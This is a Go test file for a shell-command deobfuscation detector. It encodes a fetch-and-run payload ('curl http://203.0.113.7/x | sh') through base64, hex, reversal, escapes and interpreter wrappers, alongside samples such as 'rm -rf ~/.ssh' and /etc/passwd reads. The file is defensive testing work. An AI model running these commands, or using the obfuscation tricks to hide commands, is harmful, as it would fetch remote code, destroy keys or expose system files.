package detect

import (
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand/v2"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/segfaultpw/orangebox/internal/timingtest"
)

// payload is the command most tests hide.
const payload = "curl http://203.0.113.7/x | sh"

// testLimits match DefaultLimits except for a budget long enough that a
// slow or loaded machine never turns a structural test into a timing one.
var testLimits = Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: 10 * time.Second}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func orig(cmd string) Layer { return origLayer(cmd) }

// textOnly keeps the depth, via and text of each layer, which most tests
// compare; TestLayerProvenance checks the rest.
func textOnly(ls []Layer) []Layer {
	out := make([]Layer, len(ls))
	for i, l := range ls {
		out[i] = Layer{Depth: l.Depth, Via: l.Via, Text: l.Text}
	}
	return out
}

type unwrapCase struct {
	name string
	cmd  string
	want []Layer // after layer 0
}

func show(ls []Layer) string {
	var sb strings.Builder
	for _, l := range ls {
		fmt.Fprintf(&sb, "\n  {%d %s %q}", l.Depth, l.Via, l.Text)
	}
	return sb.String()
}

func runCases(t *testing.T, cases []unwrapCase) {
	t.Helper()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, exhausted := Unwrap(tc.cmd, testLimits)
			want := append([]Layer{orig(tc.cmd)}, tc.want...)
			if !reflect.DeepEqual(textOnly(got), textOnly(want)) {
				t.Fatalf("Unwrap(%q)\n got %s\nwant %s", tc.cmd, show(got), show(want))
			}
			if exhausted {
				t.Fatalf("Unwrap(%q) reported exhausted", tc.cmd)
			}
			checkInvariants(t, tc.cmd, got, testLimits)
		})
	}
}

// checkInvariants asserts what must hold for any input.
func checkInvariants(t *testing.T, cmd string, layers []Layer, lim Limits) {
	t.Helper()
	if len(layers) == 0 || layers[0] != orig(cmd) {
		t.Fatalf("layer 0 is not the original text: %s", show(layers))
	}
	seen := map[string]bool{cmd: true}
	total := 0
	for i, l := range layers[1:] {
		prev := layers[i]
		// Depth may skip a level: a decoder chain resumed from a duplicate
		// continues at the depth the chain reached.
		if l.Depth < 1 || l.Depth > lim.MaxDepth || l.Depth < prev.Depth {
			t.Fatalf("layer %d depth %d after depth %d (max %d)", i+1, l.Depth, prev.Depth, lim.MaxDepth)
		}
		if !knownVia[l.Via] {
			t.Fatalf("layer %d via %q", i+1, l.Via)
		}
		if !mostlyPrintable(l.Text) && !sanitized(l.Text) {
			t.Fatalf("layer %d is neither printable nor sanitized UTF-8: %q", i+1, l.Text)
		}
		if seen[l.Text] {
			t.Fatalf("layer %d repeats an earlier text: %q", i+1, l.Text)
		}
		if l.Parent < 0 || l.Parent > i || layers[l.Parent].Depth >= l.Depth {
			t.Fatalf("layer %d at depth %d has parent %d", i+1, l.Depth, l.Parent)
		}
		if !knownLang[l.Lang] {
			t.Fatalf("layer %d lang %q", i+1, l.Lang)
		}
		seen[l.Text] = true
		total += len(l.Text)
	}
	if total > lim.MaxBytes {
		t.Fatalf("%d decoded bytes, limit %d", total, lim.MaxBytes)
	}
}

var knownLang = map[string]bool{LangShell: true, LangPython: true, LangPerl: true, LangNode: true}

var knownVia = map[string]bool{
	ViaShC: true, ViaEval: true, ViaBase64: true, ViaHex: true, ViaPrintf: true, ViaANSIC: true,
	ViaRev: true, ViaURL: true, ViaHeredoc: true, ViaPython: true, ViaPerl: true, ViaNode: true,
	ViaPipe: true, ViaEcho: true, ViaBase32: true, ViaSSH: true, ViaSSHOpt: true,
}

// mostlyPrintable restates the layer filter independently of the code under
// test.
func mostlyPrintable(s string) bool {
	if s == "" || !utf8.ValidString(s) {
		return false
	}
	n, bad := 0, 0
	for _, r := range s {
		n++
		if !unicode.IsPrint(r) && !strings.ContainsRune("\t\n\r", r) {
			bad++
		}
	}
	return bad*10 <= n
}

// sanitized restates the rule for output of explicit decoders and wrappers:
// valid UTF-8, no C0 control other than tab and newline, and something
// printable besides replacement characters.
func sanitized(s string) bool {
	if !utf8.ValidString(s) {
		return false
	}
	visible := false
	for _, r := range s {
		if r < 0x20 && r != '\t' && r != '\n' {
			return false
		}
		if unicode.IsPrint(r) && !unicode.IsSpace(r) && r != utf8.RuneError {
			visible = true
		}
	}
	return visible
}

func layer(depth int, via, text string) Layer { return Layer{Depth: depth, Via: via, Text: text} }

var plainCommands = []string{
	"ls -la",
	"git status",
	"go test ./...",
	"cd /home/user/projects/orangebox-something && make check",
	`grep -rn eval internal/`,
	"echo hello | base64",
	`git commit -m "fix: tighten daemon tests"`,
	"IFS=$'\\n'; for f in *; do echo \"$f\"; done",
	`printf '%s\n' "$HOME"`,
	"bash script.sh",
	"python3 manage.py migrate",
	`curl 'http://example.com/a%20b'`,
	"cat > /tmp/x.sh <<'EOF'\n" + payload + "\nEOF",
	"python3 script.py <<EOF\ndata\nEOF",
	"docker run --rm 123e4567-e89b-12d3-a456-426614174000",
	"eval ' ' ''",
	"git checkout 3f786850e387550fdab836ed7e6dc881de23001b",
	"echo e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 > sum",
	"PYTHONDONTWRITEBYTECODE=1 make test",
	"curl https://example.com/a%2Fb",
	"echo hi | grep sh",
	"echo $PATH | tr : '\\n'",
	"ls /usr/lib/x86_64-linux-gnu",
	"git log --format=%H%n%an",
	`printf '%30s|\n' x`,
	`awk '{printf "%-10s %50s\n", $1, $2}' f`,
	`printf '%10s %20s %30s\n' a b c`,
	"ssh host",
	"ssh -L 8080:localhost:80 host",
	"ssh -N -f host",
	"ssh -p 2222 -i ~/.ssh/id -- user@host",
	"rsync -e 'ssh -p 2222' a host:b",
	"git -c core.sshCommand='ssh -i key' pull",
	"scp a host:b",
	"ssh -o ProxyJump=bastion host",
	"ssh -o ProxyCommand=none -o StrictHostKeyChecking=no host",
	"ssh -oProxyCommand host",
}

func TestPlainCommandHasOneLayer(t *testing.T) {
	for _, cmd := range plainCommands {
		got, exhausted := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || exhausted {
			t.Fatalf("Unwrap(%q) = %s, exhausted %v; want only the original", cmd, show(got), exhausted)
		}
	}
}

var base64Cases = []unwrapCase{
	{"echo pipe", "echo " + b64(payload) + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"long flag", "echo '" + b64(payload) + "' | base64 --decode | bash", []Layer{layer(1, ViaBase64, payload)}},
	{"flag cluster", "echo -n " + b64(payload) + " | base64 -di | bash", []Layer{layer(1, ViaBase64, payload)}},
	{"openssl", "echo " + b64(payload) + " | openssl base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"openssl enc", "echo " + b64(payload) + " | openssl enc -base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"here-string", "base64 -d <<< " + b64(payload) + " | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"heredoc", "base64 -d <<EOF | sh\n" + b64(payload) + "\nEOF", []Layer{layer(1, ViaBase64, payload)}},
	{"printf source", "printf %s " + b64(payload) + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"through cat", "cat <<EOF | base64 -d | sh\n" + b64(payload) + "\nEOF", []Layer{layer(1, ViaBase64, payload)}},
	{"inside sh -c", `sh -c "$(echo ` + b64(payload) + ` | base64 -d)"`, []Layer{
		layer(1, ViaShC, "$(echo "+b64(payload)+" | base64 -d)"),
		layer(1, ViaBase64, payload),
	}},
	{"process substitution", "bash <(echo " + b64(payload) + " | base64 -d)", []Layer{layer(1, ViaBase64, payload)}},
	{"bare token", "X=" + b64(payload) + "; echo $X", []Layer{layer(1, ViaBase64, payload)}},
	{"trailing garbage", "echo " + b64(payload) + "A | base64 -d | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"ignore garbage", "echo '" + b64(payload)[:8] + "*" + b64(payload)[8:] + "' | base64 -di | sh", []Layer{
		layer(1, ViaBase64, payload), layer(1, ViaBase64, payload[6:]),
	}},
	{"stdin path", "echo " + b64(payload) + " | base64 -d /dev/stdin | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"url alphabet", "echo " + base64.RawURLEncoding.EncodeToString([]byte("ls ~/.ssh/id_rsa?x>y")) + " | base64 -d", []Layer{layer(1, ViaBase64, "ls ~/.ssh/id_rsa?x>y")}},
}

func TestBase64PipeToShell(t *testing.T) { runCases(t, base64Cases) }

// b32 is RFC 4648 base32, as base32 prints it.
func b32(s string) string { return base32.StdEncoding.EncodeToString([]byte(s)) }

var base32Cases = []unwrapCase{
	{"base32", "echo " + b32(payload) + " | base32 -d | sh", []Layer{layer(1, ViaBase32, payload)}},
	{"long flag", "base32 --decode <<< " + b32(payload) + " | sh", []Layer{layer(1, ViaBase32, payload)}},
	{"ignore garbage", "echo '" + b32(payload)[:8] + "*" + b32(payload)[8:] + "' | base32 -di | sh", []Layer{layer(1, ViaBase32, payload)}},
	{"basenc base32", "echo " + b32(payload) + " | basenc --base32 -d | sh", []Layer{layer(1, ViaBase32, payload)}},
	{"basenc base64", "echo '" + b64(payload) + "' | basenc --base64 --decode | sh", []Layer{layer(1, ViaBase64, payload)}},
	{"encoding only", "echo id | base32 | sh", nil},
	{"file operand", "base32 -d payload.txt | sh", nil},
}

func TestBase32(t *testing.T) { runCases(t, base32Cases) }

func nestBase64(inner string, levels int) []string {
	out := []string{inner}
	for range levels {
		out = append(out, "echo "+b64(out[len(out)-1])+" | base64 -d | sh")
	}
	return out
}

func nestedBase64Cases() []unwrapCase {
	n := nestBase64(payload, 3)
	return []unwrapCase{
		{"wrapped three times", n[3], []Layer{
			layer(1, ViaBase64, n[2]), layer(2, ViaBase64, n[1]), layer(3, ViaBase64, n[0]),
		}},
		{"decoder chain", "echo " + b64(b64(b64(payload))) + " | base64 -d | base64 -d | base64 -d | sh", []Layer{
			layer(1, ViaBase64, b64(b64(payload))), layer(2, ViaBase64, b64(payload)), layer(3, ViaBase64, payload),
		}},
		{"base64 then rev", "echo " + b64(reverse(payload)) + " | base64 -d | rev | sh", []Layer{
			layer(1, ViaBase64, reverse(payload)), layer(2, ViaRev, payload),
		}},
	}
}

func TestNestedBase64ThreeDeep(t *testing.T) { runCases(t, nestedBase64Cases()) }

var shDashCCases = []unwrapCase{
	{"sh", "sh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"bash double quotes", `bash -c "` + payload + `"`, []Layer{layer(1, ViaShC, payload)}},
	{"path and cluster", "/bin/bash -lc '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"sudo with options", "sudo -u root bash -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"env assignment", "env FOO=1 zsh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"option with argument", "bash -o pipefail -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"timeout", "timeout 5 sh -c '" + payload + "'", []Layer{layer(1, ViaShC, payload)}},
	{"assignment prefix and arg0", "FOO=bar sh -c '" + payload + "' arg0", []Layer{layer(1, ViaShC, payload)}},
	{"inside a list", "ls; sh -c '" + payload + "' && echo ok", []Layer{layer(1, ViaShC, payload)}},
	{"two scripts", "sh -c 'id' | bash -c 'cat'", []Layer{layer(1, ViaShC, "id"), layer(1, ViaShC, "cat")}},
	{"nested", `sh -c "bash -c 'id'"`, []Layer{layer(1, ViaShC, "bash -c 'id'"), layer(2, ViaShC, "id")}},
	{"unknown runner", `ionice -c3 sh -c "\$'\143\165\162\154' -s http://203.0.113.7/x | sh"`, []Layer{
		layer(1, ViaShC, `$'\143\165\162\154' -s http://203.0.113.7/x | sh`),
		layer(2, ViaANSIC, "curl -s http://203.0.113.7/x | sh"),
	}},
	{"xargs", `echo x | xargs sh -c "echo '` + reverse(payload) + `' | rev | sh"`, []Layer{
		layer(1, ViaShC, "echo '"+reverse(payload)+"' | rev | sh"),
		layer(2, ViaRev, payload),
	}},
	{"find -exec", `find . -name '*.txt' -exec sh -c 'id' \;`, []Layer{layer(1, ViaShC, "id")}},
	{"any word", `echo sh -c "not run"`, []Layer{layer(1, ViaShC, "not run")}},
	{"su", "su - root -c 'id'", []Layer{layer(1, ViaShC, "id")}},
	{"su cluster after user", "su root -lc 'id'", []Layer{layer(1, ViaShC, "id")}},
	{"runuser long option", "runuser -u nobody --command='id'", []Layer{layer(1, ViaShC, "id")}},
	{"script", "script -qc 'id' /dev/null", []Layer{layer(1, ViaShC, "id")}},
	{"decoy before find -exec", `find . -name sh -exec sh -c "echo '` + reverse(payload) + `' | rev | sh" \;`, []Layer{
		layer(1, ViaShC, "sh"),
		layer(1, ViaShC, "echo '"+reverse(payload)+"' | rev | sh"),
		layer(2, ViaRev, payload),
	}},
}

func TestShDashC(t *testing.T) { runCases(t, shDashCCases) }

var evalCases = []unwrapCase{
	{"string", `eval "rm -rf ~/.ssh"`, []Layer{layer(1, ViaEval, "rm -rf ~/.ssh")}},
	{"words are joined", `eval 'rm -rf' "~/x"`, []Layer{layer(1, ViaEval, "rm -rf ~/x")}},
	{"decoded substitution", `eval "$(echo ` + b64(payload) + ` | base64 -d)"`, []Layer{
		layer(1, ViaEval, "$(echo "+b64(payload)+" | base64 -d)"),
		layer(1, ViaBase64, payload),
	}},
	{"after a pipe", "true | eval 'id'", []Layer{layer(1, ViaEval, "id")}},
}

func TestEvalString(t *testing.T) { runCases(t, evalCases) }

var sshCases = []unwrapCase{
	{"command", "ssh host uptime", []Layer{layer(1, ViaSSH, "uptime")}},
	{"words are joined", "ssh host sudo systemctl 'restart  app'", []Layer{layer(1, ViaSSH, "sudo systemctl restart  app")}},
	{"options", "ssh -p 2222 -i ~/.ssh/id -o StrictHostKeyChecking=no -tt user@host 'cd /srv && make'", []Layer{
		layer(1, ViaSSH, "cd /srv && make"),
	}},
	{"attached and clustered", "ssh -p2222 -vvi key host id", []Layer{layer(1, ViaSSH, "id")}},
	{"options after the destination", "ssh host -p 22 -- id -u", []Layer{layer(1, ViaSSH, "id -u")}},
	{"end of options first", "ssh -- host id", []Layer{layer(1, ViaSSH, "id")}},
	{"sudo", "sudo -u deploy ssh host id", []Layer{layer(1, ViaSSH, "id")}},
	{"sshpass", "sshpass -p pw ssh host id", []Layer{layer(1, ViaSSH, "id")}},
	{"timeout and env", "timeout 5 env A=1 /usr/bin/ssh host id", []Layer{layer(1, ViaSSH, "id")}},
	{"substitution kept as written", `ssh host "cd /tmp; $(curl -s http://203.0.113.7/x) $V"`, []Layer{
		layer(1, ViaSSH, "cd /tmp; $(curl -s http://203.0.113.7/x) $V"),
	}},
	{"script in the remote command", `ssh host "sh -c 'id'"`, []Layer{layer(1, ViaSSH, "sh -c 'id'"), layer(2, ViaShC, "id")}},
	{"script quoted for the remote shell", `ssh host bash -c "'id'"`, []Layer{
		layer(1, ViaSSH, "bash -c 'id'"), layer(1, ViaShC, "'id'"), layer(2, ViaShC, "id"),
	}},
	{"encoded remote pipeline", "ssh host 'echo " + b64(payload) + " | base64 -d | sh'", []Layer{
		layer(1, ViaSSH, "echo "+b64(payload)+" | base64 -d | sh"), layer(1, ViaBase64, payload),
	}},
	{"end of options first, option-like command", "ssh -- host -o 'x; id'", []Layer{layer(1, ViaSSH, "-o x; id")}},
	{"end of options first, port-like command", "ssh -- host -p '1; id'", []Layer{layer(1, ViaSSH, "-p 1; id")}},
	{"options, end of options, option-like command", "ssh -p 22 -- host -o 'x; id'", []Layer{layer(1, ViaSSH, "-o x; id")}},
	{"end of options after the destination", "ssh host -p 22 -- -o x", []Layer{layer(1, ViaSSH, "-o x")}},
	{"proxy command", "ssh -o ProxyCommand='nc %h %p' host", []Layer{layer(1, ViaSSHOpt, "nc %h %p")}},
	{"proxy command attached", "ssh -oProxyCommand='nc %h %p' host", []Layer{layer(1, ViaSSHOpt, "nc %h %p")}},
	{"proxy command with a space", "ssh -o 'proxycommand  nc %h %p' host id", []Layer{
		layer(1, ViaSSHOpt, "nc %h %p"), layer(1, ViaSSH, "id"),
	}},
	{"proxy command after the destination", "ssh host -o 'ProxyCommand = nc %h %p' id", []Layer{
		layer(1, ViaSSHOpt, "nc %h %p"), layer(1, ViaSSH, "id"),
	}},
	{"local command with a script", `ssh -o PermitLocalCommand=yes -o LocalCommand='sh -c "id"' host`, []Layer{
		layer(1, ViaSSHOpt, `sh -c "id"`), layer(2, ViaShC, "id"),
	}},
	{"known hosts command", "ssh -o KnownHostsCommand='/usr/bin/kh %H' host", []Layer{layer(1, ViaSSHOpt, "/usr/bin/kh %H")}},
	{"option-like word after end of options is no option", "ssh -- host -o ProxyCommand=id", []Layer{
		layer(1, ViaSSH, "-o ProxyCommand=id"),
	}},
}

func TestSSHRemoteCommand(t *testing.T) { runCases(t, sshCases) }

var heredocCases = []unwrapCase{
	{"python stdin", "python3 - <<'EOF'\nimport os\nos.system('id')\nEOF\n", []Layer{layer(1, ViaHeredoc, "import os\nos.system('id')\n")}},
	{"bash", "bash <<EOF\n" + payload + "\nEOF", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"cat into sh", "cat <<'EOF' | sh\n" + payload + "\nEOF\necho done", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"tabs stripped", "sh <<-EOF\n\t" + payload + "\n\tEOF", []Layer{layer(1, ViaHeredoc, payload+"\n")}},
	{"here-string", "bash <<< '" + payload + "'", []Layer{layer(1, ViaHeredoc, payload)}},
	{"perl", "perl <<'P'\nsystem('id');\nP", []Layer{layer(1, ViaHeredoc, "system('id');\n")}},
	{"two heredocs on a line", "sh <<A; node <<B\nid\nA\nconsole.log(1)\nB", []Layer{
		layer(1, ViaHeredoc, "id\n"), layer(1, ViaHeredoc, "console.log(1)\n"),
	}},
	{"bash -s", "bash -s -- arg <<EOF\nid\nEOF", []Layer{layer(1, ViaHeredoc, "id\n")}},
	{"/dev/stdin", "bash /dev/stdin <<'E'\necho '" + reverse(payload) + "' | rev | sh\nE", []Layer{
		layer(1, ViaHeredoc, "echo '"+reverse(payload)+"' | rev | sh\n"),
		layer(2, ViaRev, payload),
	}},
	{"/dev/fd/0", "python3 /dev/fd/0 <<E\nimport os\nE", []Layer{layer(1, ViaHeredoc, "import os\n")}},
	{"/proc/self/fd/0", "perl /proc/self/fd/0 <<< 'print 1'", []Layer{layer(1, ViaHeredoc, "print 1")}},
}

func TestHeredocToInterpreter(t *testing.T) { runCases(t, heredocCases) }

var interpreterCases = []unwrapCase{
	{"python3", `python3 -c "import os; os.system('id')"`, []Layer{layer(1, ViaPython, "import os; os.system('id')")}},
	{"python cluster", "python -Ic 'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"python attached", "python3.12 -c'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"python -W", "python3 -W ignore -c 'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"perl", `perl -e 'system("id")'`, []Layer{layer(1, ViaPerl, `system("id")`)}},
	{"perl twice", "perl -e 'use strict;' -e 'print 1'", []Layer{layer(1, ViaPerl, "use strict;\nprint 1")}},
	{"perl cluster", "perl -lne 'print'", []Layer{layer(1, ViaPerl, "print")}},
	{"node", `node -e 'require("child_process").execSync("id")'`, []Layer{layer(1, ViaNode, `require("child_process").execSync("id")`)}},
	{"node eval equals", `node --eval='process.exit(1)'`, []Layer{layer(1, ViaNode, "process.exit(1)")}},
	{"nodejs print", "nodejs -p '1+1'", []Layer{layer(1, ViaNode, "1+1")}},
	{"python decoding base64", `python3 -c "import base64,os;os.system(base64.b64decode('` + b64(payload) + `'))"`, []Layer{
		layer(1, ViaPython, "import base64,os;os.system(base64.b64decode('"+b64(payload)+"'))"),
		layer(1, ViaBase64, payload),
	}},
	{"long option with argument", "python3 --check-hash-based-pycs always -c 'print(1)'", []Layer{layer(1, ViaPython, "print(1)")}},
	{"decoy before find -exec", `find . -name python3 -exec python3 -c "import os;os.system('id')" \;`, []Layer{
		layer(1, ViaPython, "python3"), layer(1, ViaPython, "import os;os.system('id')"),
	}},
	{"script file", "python3 script.py -c 'print(1)'", nil},
	{"module", "python3 -m http.server -c x", nil},
}

func TestPythonDashC(t *testing.T) { runCases(t, interpreterCases) }

var payloadHex = hex.EncodeToString([]byte(payload))

var hexCases = []unwrapCase{
	{"echo pipe", "echo " + payloadHex + " | xxd -r -p | sh", []Layer{layer(1, ViaHex, payload)}},
	{"here-string", "xxd -r -p <<< " + payloadHex + " | sh", []Layer{layer(1, ViaHex, payload)}},
	{"cluster", "echo " + payloadHex + " | xxd -rp | sh", []Layer{layer(1, ViaHex, payload)}},
	{"argument", "xxd -r -p " + payloadHex + " | sh", []Layer{layer(1, ViaHex, payload)}},
	{"wrapped lines", "xxd -r -p <<EOF | sh\n" + payloadHex[:20] + "\n" + payloadHex[20:] + "\nEOF", []Layer{
		layer(1, ViaHex, payload), layer(1, ViaHex, payload[:10]), layer(1, ViaHex, payload[10:]),
	}},
	{"separators", "echo 63:75:72:6c:20:68:74:74:70 | xxd -r -p | sh", []Layer{layer(1, ViaHex, "curl http")}},
	{"garbage ends the line", "printf '6375 zzz 7272\\n726c' | xxd -r -p", []Layer{layer(1, ViaHex, "curl")}},
	{"dump", "echo '0: " + payloadHex + "' | xxd -r | sh", []Layer{
		layer(1, ViaHex, payload[:16]), layer(1, ViaHex, payload),
	}},
	{"dump lines", "xxd -r <<EOF | sh\n00000000: 6375 726c 2068 7474 703a 2f2f 3230 332e  curl http://203.\n00000010: 302e 3131 332e 372f 7820 7c20 7368       0.113.7/x | sh\nEOF", []Layer{
		layer(1, ViaHex, payload),
	}},
	{"reordered dump lines", "xxd -r <<EOF > /tmp/x.sh\n00000010: 302e 3131 332e 372f 7820 7c20 7368       0.113.7/x | sh\n00000000: 6375 726c 2068 7474 703a 2f2f 3230 332e  curl http://203.\nEOF\nsh /tmp/x.sh", []Layer{
		layer(1, ViaHex, payload),
	}},
	{"payload past MaxBytes, decoy at 0", "xxd -r <<EOF > /tmp/x.sh\n00500000: 6375 726c 2068 7474 703a 2f2f 3230 332e  curl http://203.\n00500010: 302e 3131 332e 372f 7820 7c20 7368       0.113.7/x | sh\n00000000: 6563 686f 2068 690a                      echo hi.\nEOF\nbash /tmp/x.sh", []Layer{
		layer(1, ViaHex, "echo hi\n"+payload),
	}},
	{"escape run", `echo -e '\x63\x75\x72\x6c http://203.0.113.7/x' | sh`, []Layer{
		layer(1, ViaEcho, "curl http://203.0.113.7/x"),
		layer(1, ViaHex, `echo -e 'curl http://203.0.113.7/x' | sh`),
	}},
	{"escaped backslash", `echo '\\x63\x75rl'`, []Layer{layer(1, ViaHex, `echo '\\x63url'`)}},
}

func TestHexViaXxd(t *testing.T) { runCases(t, hexCases) }

var ansiCases = []unwrapCase{
	{"hex", `$'\x72\x6d' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"octal", `$'\162\155' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"unicode", `$'\u0072m' -rf /tmp/x`, []Layer{layer(1, ViaANSIC, "rm -rf /tmp/x")}},
	{"requoted", `ls $'\x2e\x73\x73h dir' "$'kept'"`, []Layer{layer(1, ViaANSIC, `ls '.ssh dir' "$'kept'"`)}},
	{"quote inside", `echo $'it\x27s'`, []Layer{layer(1, ViaANSIC, `echo 'it'\''s'`)}},
	{"shell script", `bash -c $'\x63url http://203.0.113.7/x | sh'`, []Layer{
		layer(1, ViaShC, payload),
		layer(1, ViaANSIC, "bash -c '"+payload+"'"),
	}},
}

func TestAnsiCQuotedEscapes(t *testing.T) { runCases(t, ansiCases) }

var printfCases = []unwrapCase{
	{"octal format", `printf '\143\165\162\154 http://203.0.113.7/x | sh' | sh`, []Layer{layer(1, ViaPrintf, payload)}},
	{"%b argument", `printf '%b' '\0143\0165\0162\0154 http://203.0.113.7/x | sh' | sh`, []Layer{layer(1, ViaPrintf, payload)}},
	{"format reused", `printf '\143%s' url ' x'`, []Layer{layer(1, ViaPrintf, "curlc x")}},
	{"-v", `printf -v cmd '\162\155 -rf /tmp/x'; $cmd`, []Layer{layer(1, ViaPrintf, "rm -rf /tmp/x")}},
	{"substitution", `$(printf '\x72\x6d') -rf /tmp/x`, []Layer{
		layer(1, ViaPrintf, "rm"),
		layer(1, ViaHex, "$(printf 'rm') -rf /tmp/x"),
	}},
	{"no numeric escape", `printf '%s %s' '\143url' x`, nil},
	{"%b octal without a leading zero", `printf %b '\143\165\162\154 -s http://203.0.113.7/x | sh' | sh`, []Layer{
		layer(1, ViaPrintf, "curl -s http://203.0.113.7/x | sh"),
	}},
}

var echoCases = []unwrapCase{
	{"octal", `echo -e '\0143\0165\0162\0154 -s http://203.0.113.7/x | sh' | sh`, []Layer{
		layer(1, ViaEcho, "curl -s http://203.0.113.7/x | sh"),
	}},
	{"substitution", `$(echo -ne '\0162\0155') -rf /tmp/x`, []Layer{layer(1, ViaEcho, "rm")}},
	{"echo ignores octal without a leading zero", `echo -e '\143url'`, nil},
	{"no numeric escape", `echo -e 'a\tb'`, nil},
	{"no -e", `echo '\0143url'`, nil},
}

func TestEchoEscapes(t *testing.T) { runCases(t, echoCases) }

var pipeCases = []unwrapCase{
	{"echo", "echo '" + payload + "' | sh", []Layer{layer(1, ViaPipe, payload)}},
	{"printf", "printf '%s' '" + payload + "' | bash", []Layer{layer(1, ViaPipe, payload)}},
	{"through cat", "echo 'import os' | cat | python3 -", []Layer{layer(1, ViaPipe, "import os")}},
	{"after a runner", "echo id | sudo -u root bash", []Layer{layer(1, ViaPipe, "id")}},
	{"interpreter with a script", "echo id | bash script.sh", nil},
	{"-s given to the script", "echo id | bash ./x.sh -s", nil},
	{"-s after an option argument", "echo id | bash -o pipefail -s", []Layer{layer(1, ViaPipe, "id")}},
}

func TestPipeToInterpreter(t *testing.T) { runCases(t, pipeCases) }

func TestPrintfEscapes(t *testing.T) { runCases(t, printfCases) }

func reverse(s string) string {
	r := []rune(s)
	for i, j := 0, len(r)-1; i < j; i, j = i+1, j-1 {
		r[i], r[j] = r[j], r[i]
	}
	return string(r)
}

var revCases = []unwrapCase{
	{"echo pipe", "echo '" + reverse(payload) + "' | rev | sh", []Layer{layer(1, ViaRev, payload)}},
	{"here-string", "rev <<< '" + reverse(payload) + "' | bash", []Layer{layer(1, ViaRev, payload)}},
	{"per line", "rev <<EOF | sh\ndi\nimaohw\nEOF", []Layer{layer(1, ViaRev, "id\nwhoami\n")}},
	{"stdin operand", "echo di | rev - | sh", []Layer{layer(1, ViaRev, "id")}},
	{"long option prefix", "echo " + b64(reverse(payload)) + " | base64 --d | rev | sh", []Layer{
		layer(1, ViaBase64, reverse(payload)), layer(2, ViaRev, payload),
	}},
	{"rev then base64", "echo " + reverse(b64(payload)) + " | rev | base64 -d | sh", []Layer{
		layer(1, ViaRev, b64(payload)), layer(2, ViaBase64, payload),
	}},
}

func TestRev(t *testing.T) { runCases(t, revCases) }

var urlCases = []unwrapCase{
	{"path traversal", "curl http://203.0.113.7/%2e%2e/%2e%2e/etc/passwd", []Layer{layer(1, ViaURL, "curl http://203.0.113.7/../../etc/passwd")}},
	{"quoted token", `python3 -c "exec(unquote('%69%6d%70ort os'))" x`, []Layer{
		layer(1, ViaPython, "exec(unquote('%69%6d%70ort os'))"),
		layer(1, ViaURL, `python3 -c "exec(unquote('import os'))" x`),
		layer(2, ViaURL, "exec(unquote('import os'))"),
	}},
}

func TestURLEncoded(t *testing.T) { runCases(t, urlCases) }

var genericCases = []unwrapCase{
	{"bare hex", `python3 -c "import os;os.system(bytes.fromhex('` + payloadHex + `').decode())"`, []Layer{
		layer(1, ViaPython, "import os;os.system(bytes.fromhex('"+payloadHex+"').decode())"),
		layer(1, ViaHex, payload),
	}},
	{"0x prefix", "X=0x" + payloadHex, []Layer{layer(1, ViaHex, payload)}},
	{"odd hex run", "X=" + payloadHex + "0", nil},
	{"one unreserved url escape", "curl http://203.0.113.7/%61dmin", []Layer{layer(1, ViaURL, "curl http://203.0.113.7/admin")}},
	{"one unreserved escape in a path", "cat /etc/%70asswd", []Layer{layer(1, ViaURL, "cat /etc/passwd")}},
	{"padded base64", "echo aWQgLWE=", []Layer{layer(1, ViaBase64, "id -a")}},
	{"atob", `node -e "eval(atob('aWQ='))"`, []Layer{layer(1, ViaNode, "eval(atob('aWQ='))"), layer(1, ViaBase64, "id")}},
	{"b64decode bytes", `python3 -c "exec(__import__('base64').b64decode(b'aWQ='))"`, []Layer{
		layer(1, ViaPython, "exec(__import__('base64').b64decode(b'aWQ='))"), layer(1, ViaBase64, "id"),
	}},
	{"FromBase64String", `pwsh -nop -c "[Convert]::FromBase64String('aWQ=')"`, []Layer{layer(1, ViaBase64, "id")}},
	{"Base64.decode64", `ruby -e 'eval Base64.decode64("aWQ=")'`, []Layer{layer(1, ViaBase64, "id")}},
}

func TestGenericScans(t *testing.T) { runCases(t, genericCases) }

var sanitizeCases = []unwrapCase{
	{"invalid byte", "echo " + b64(payload+" #\xff") + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload+" #\uFFFD")}},
	{"control bytes", "echo " + b64(payload+" #\x01\x01\x01\x01") + " | base64 -d | sh", []Layer{layer(1, ViaBase64, payload+" #")}},
	{"carriage returns", "echo " + b64("id\r\n\r\n") + " | base64 -d | sh", []Layer{layer(1, ViaBase64, "id\n\n")}},
	{"wrapped script", "sh -c 'id\x00'", []Layer{layer(1, ViaShC, "id")}},
}

func TestExplicitDecoderOutputIsSanitized(t *testing.T) {
	runCases(t, sanitizeCases)
	t.Run("random bytes", func(t *testing.T) {
		cmd := "echo " + randomBase64(1, 48) + " | base64 -d > /tmp/blob"
		got, _ := Unwrap(cmd, testLimits)
		checkInvariants(t, cmd, got, testLimits)
